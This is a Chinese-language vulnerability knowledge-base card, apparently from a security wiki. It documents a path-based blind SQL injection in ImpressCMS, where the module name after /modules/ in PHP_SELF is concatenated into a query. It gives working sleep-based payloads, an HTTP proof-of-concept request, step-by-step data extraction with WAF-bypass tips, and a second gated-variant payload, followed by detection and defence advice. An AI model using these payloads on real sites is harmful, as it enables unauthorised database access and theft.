---
id: web-generic-sqli-impresscms-php-self-module-dirname
title: ImpressCMS PHP_SELF 路径段进 getByDirname 查询：/modules/ 后的目录名未过滤导致路径型 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: impresscms-php-self-module-dirname-sqli
tags:
- php
- sqli
- path-injection
- php-self
- impresscms
- cms
- blind
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1191
  verified_at: '2026-12-13T21:56:06+08:00'
  notes: 已对照原文核对：Handler::service 从 PHP_SELF 的 /modules/ 后取 url_arr[2] 传入 getByDirname，WHERE dirname 单引号直拼无过滤，payload admin.php/modules/system\x27 and sleep(2) and \x271 与原文一致；原文无图片，未给版本号未设 affected_versions；res/_cache 门控变体与 REQUEST_URI 回显 XSS 已按原文并入变体或既有卡，skipped 成立；无赛事名与 source 字段；dedup 0 duplicate
url: /docs/web/generic/sqli/web-generic-sqli-impresscms-php-self-module-dirname/
draft: false
kb_aliases:
- PHP_SELF 注入
- ImpressCMS SQL 注入
- getByDirname 注入
- 路径型 SQL 注入
- /modules/ 路径拼接
---

## 一句话结论

ImpressCMS 后台入口 `admin.php` 会调用 `Handler::service(true)`，把 `$_SERVER['PHP_SELF']` 从 `/modules/` 处截断后按 `/` 分割，第三段（模块目录名）直接作为 `dirname` 拼进 `SELECT * FROM <prefix>modules WHERE dirname = '...'`，没有任何转义；由于 `PHP_SELF` 是原始请求路径，可以在 `/modules/` 后直接写单引号闭合和 SQL 片段——URL `admin.php/modules/system' and sleep(2) and '1` 即可触发时间盲注。

## 原理

- **输入源是路径而非参数**：`$_SERVER['PHP_SELF']` 来自请求路径（含 PATH_INFO），不是 GET/POST 参数。常见过滤与 WAF 只遍历参数，路径段经常被当成“路由结构”忽略，因此可以直接携带引号与 SQL 关键字。
- **取值链**：`Handler::service($inAdmin=TRUE)` 执行 `$url_arr = explode('/', strstr($_SERVER['PHP_SELF'], '/modules/'));`，对 `/admin.php/modules/<x>` 得到 `['', 'modules', '<x>']`，再把 `$url_arr[2]` 交给 `icms_module` 的 `getByDirname($dirname, TRUE)`。
- **拼 SQL**：`getByDirname()` 在缓存未命中时执行 `$sql = "SELECT * FROM " . $this->db->prefix('modules') . " WHERE dirname = '" . trim($dirname) . "'"`，`$dirname` 原样进入单引号字符串，无参数化、无转义。
- **为什么 payload 成立**：把 `dirname` 写成 `system' and sleep(2) and '1`，SQL 变为 `WHERE dirname = 'system' and sleep(2) and '1'`，条件恒真且执行 `sleep(2)`，页面响应延迟即可确认注入；同理可换成布尔或报错条件提取数据。
- **为什么单引号能到服务端**：URL 路径中的 `'` 是合法字符，浏览器与常见服务器都会原样传递（空格用 `%20` 或原始 socket 发送）；与 query 参数不同，这里没有 URL 编码/参数过滤环节。

## 触发条件

- 目标为使用该 `Handler::service` 逻辑（从 `PHP_SELF` 的 `/modules/` 之后取模块目录名）的 ImpressCMS 版本。
- 访问 `admin.php` 使 `inAdmin` 为真并进入模块解析分支。
- Web 服务器允许 PATH_INFO（`admin.php/modules/...` 能路由到 admin.php）。
- 数据库为 MySQL（`sleep()` 可用）或可用其它时间/布尔函数。

## 利用步骤

1. 确认入口：直接访问 `http://target/admin.php/modules/system`，页面正常（或报模块不存在）说明该分支被走到。
2. 构造时间盲注：`http://target/admin.php/modules/system' and sleep(2) and '1`（空格编码为 `%20`），观察响应延迟约 2 秒。
3. 将 `sleep(2)` 替换为布尔条件或报错表达式（如 `and (select ...)`），按延迟/报错差异逐位提取数据。
4. 若 WAF 只检查参数，路径注入通常可直接绕过；必要时对关键字做大小写/注释变形。

## PoC

```http
GET /admin.php/modules/system'%20and%20sleep(2)%20and%20'1 HTTP/1.1
Host: target
```

```text
实际 SQL：SELECT * FROM <prefix>modules WHERE dirname = 'system' and sleep(2) and '1'
观察：响应延迟约 2 秒（时间盲注成立）
```

说明：原文在本地安装环境以 sleep(2) 延迟复现；未给出具体版本号与数据提取细节。

## 变体与关联

- **同类路径段注入**：[[web-generic-sqli-cms-request-uri-path-language-blind]]（语言路由把 REQUEST_URI 路径段拼进查询）、[[web-generic-sqli-jizhicms-jizhi-route-fallback-url-path]]（路由回退 + REQUEST_URI 第一段注入）；本卡是 PHP_SELF + `/modules/` 分隔 + 模块目录名的另一 sink。
- **门控变体**：审计中常见的另一形态是先用 `substr($uri,-4)` 判断 `.jpg/.gif/.png` 后缀、`substr($uri,0,11)` 判断 `res/_cache/` 前缀，通过后 `explode('/')` 取段拼进 SQL，payload 形如 `index.php/res/_cache/a'-sleep(3)-'/test/test.jpg`；前缀/后缀门控依赖具体应用，原文未给出产品与版本。
- **同根因 XSS**：把 `PHP_SELF`/`REQUEST_URI` 直接 echo 到页面会形成反射型 XSS（路径中的引号与标签），属于同一“路径输入未当作输入处理”的根因。
- **为什么路径注入常被漏防**：参数过滤、CSRF 校验、WAF 规则多围绕 query/body；`PHP_SELF`/`REQUEST_URI` 由服务器拼接，开发者默认其“可信”。

## 检测与防御

- **检测**：访问路径中出现单引号、`sleep(`、`and`/`or`、注释符等 SQL 片段；`admin.php/modules/` 之后出现非模块名合法字符；同一 URL 的响应时间随路径内容变化；Web 日志中出现带引号的可疑 404/500 路径。
- **防御**：模块目录名做白名单/正则校验（如 `^[a-zA-Z0-9_-]+$`）；SQL 使用参数化查询，`dirname` 作为绑定参数；不要将 `PHP_SELF`/`REQUEST_URI` 当作业务输入；过滤与 WAF 规则覆盖 URL 路径段；错误信息不回显 SQL。
